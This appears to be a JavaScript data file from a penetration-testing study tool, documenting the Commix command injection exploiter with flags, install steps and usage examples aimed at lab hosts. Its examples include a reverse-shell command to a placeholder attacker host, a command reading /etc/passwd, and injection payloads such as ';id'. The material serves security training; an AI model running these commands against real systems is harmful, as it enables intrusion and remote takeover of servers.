// NullPath Tool — Commix (Expanded)
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'commix', name: 'Commix', category: ToolCategory.WEB_EXPLOIT, tier: ToolTier.TIER_2,
  platforms: ['Linux'], website: 'https://github.com/commixproject/commix', github: 'https://github.com/commixproject/commix',
  attackPhases: [AttackPhase.FOOTHOLD],
  whatItIs: {
    oneLiner: 'Automated OS command injection detection and exploitation tool.',
    longDescription: 'Commix (Command Injection Exploiter) automatically detects and exploits command injection vulnerabilities in web applications. It tests for both results-based and blind injection techniques, supports multiple injection types (classic, eval-based, time-based), and can escalate to an interactive pseudo-shell.',
    keyCapabilities: [
      'Automatic command injection detection', 'Results-based injection', 'Blind injection (time-based)',
      'Multiple injection techniques', 'Interactive pseudo-shell', 'File upload through injection',
      'Custom header/cookie injection testing', 'Proxy support (Burp integration)',
    ],
  },
  installation: { methods: [{ platform: 'Kali', command: 'sudo apt install commix', notes: 'Pre-installed' }, { platform: 'pip', command: 'pip3 install commix', notes: '' }], verifyCommand: 'commix -h', requiredPrivileges: 'None' },
  coreConcepts: [
    { name: 'Key Flags', items: [
      { flag: '-u', name: 'URL', description: 'Target URL with injectable parameter', difficulty: Difficulty.BEGINNER },
      { flag: '--data', name: 'POST Data', description: 'POST body data', difficulty: Difficulty.BEGINNER },
      { flag: '-p', name: 'Parameter', description: 'Specify which parameter to test', difficulty: Difficulty.BEGINNER },
      { flag: '--cookie', name: 'Cookie', description: 'Session cookies for auth', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--os-cmd', name: 'OS Command', description: 'Execute specific OS command', difficulty: Difficulty.BEGINNER },
      { flag: '--level', name: 'Level', description: 'Test level 1-3 (more = more techniques)', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--batch', name: 'Batch', description: 'Non-interactive mode', difficulty: Difficulty.BEGINNER },
    ]},
    { name: 'Injection Techniques', items: [
      { flag: '--technique=c', name: 'Classic', description: 'Results reflected in response (;id, |id, $(id))', difficulty: Difficulty.BEGINNER },
      { flag: '--technique=e', name: 'Eval-based', description: 'Code evaluation injection', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--technique=t', name: 'Time-based', description: 'Detect via response time (blind)', difficulty: Difficulty.INTERMEDIATE },
      { flag: '--technique=f', name: 'File-based', description: 'Write results to file, read back', difficulty: Difficulty.ADVANCED },
    ]},
  ],
  beginnerUsage: [
    { title: 'Test GET Parameter', command: 'commix -u "http://target.htb/ping?ip=127.0.0.1" --batch', explanation: 'Test the "ip" parameter for command injection.', output: '[+] The parameter \'ip\' is vulnerable to results based command injection\ncommix(os_shell)> id\nuid=33(www-data) gid=33(www-data)' },
    { title: 'Test POST Parameter', command: 'commix -u "http://target.htb/api/check" --data="host=127.0.0.1" -p host --batch', explanation: 'Test POST parameter for injection.' },
    { title: 'Execute Specific Command', command: 'commix -u "http://target.htb/ping?ip=127.0.0.1" --os-cmd="cat /etc/passwd"', explanation: 'Run a single command through the injection point.' },
  ],
  intermediateUsage: [
    { title: 'Blind Injection (Time-based)', command: 'commix -u "http://target.htb/ping?ip=127.0.0.1" --technique=t --batch', explanation: 'Detect injection via response time delays when output isn\'t visible.' },
    { title: 'Authenticated Testing', command: 'commix -u "http://target.htb/admin/exec?cmd=test" --cookie="session=abc123" --batch', explanation: 'Test behind authentication with session cookies.' },
    { title: 'Reverse Shell via Injection', command: 'commix -u "http://target.htb/ping?ip=127.0.0.1" --os-cmd="bash -i >& /dev/tcp/ATTACKER/4444 0>&1"', explanation: 'Escalate from command injection to reverse shell.' },
  ],
  commonMistakes: [
    { mistake: 'Not trying POST/JSON endpoints', why: 'Command injection often hides in POST parameters, not just GET.', fix: 'Test all parameter types: --data for POST, -p to specify which parameter.' },
    { mistake: 'Giving up after classic technique fails', why: 'Some injections are blind — no output in response.', fix: 'Try --technique=t for time-based blind injection.' },
    { mistake: 'Not URL-encoding payloads', why: 'Special characters break in URLs without encoding.', fix: 'Commix handles encoding automatically, but verify manually if custom payloads fail.' },
  ],
  seeAlso: { tools: ['burpsuite', 'sqlmap', 'curl'], technologies: [], externalLinks: [] },
};
